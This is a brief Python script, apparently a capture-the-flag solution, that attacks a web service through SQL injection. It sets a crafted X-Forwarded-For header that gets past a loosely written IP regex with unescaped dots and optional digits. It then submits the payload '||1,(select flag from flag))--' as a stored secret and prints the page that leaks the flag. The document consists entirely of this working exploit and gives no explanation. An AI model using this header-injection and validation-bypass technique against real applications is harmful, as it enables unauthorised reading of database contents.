import sys, re, urllib.request, http.cookiejar, urllib.parse
base = sys.argv[1].rstrip("/")
R = r"\d{,3}.\d{,3}.\d{,3}.\d{,3}"
ip_set = "11'"        # stored ip becomes "11', 1"
ip_get = "11', 1"
secret = "||1,(select flag from flag))--"
assert re.fullmatch(R, ip_set, re.ASCII) and re.fullmatch(R, ip_get, re.ASCII)
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.addheaders = [("X-Forwarded-For", ip_set)]
op.open(base + "/set", urllib.parse.urlencode({"secret": secret}).encode()).read()
op.addheaders = [("X-Forwarded-For", ip_get)]
print(op.open(base + "/").read().decode(), file=sys.stderr)
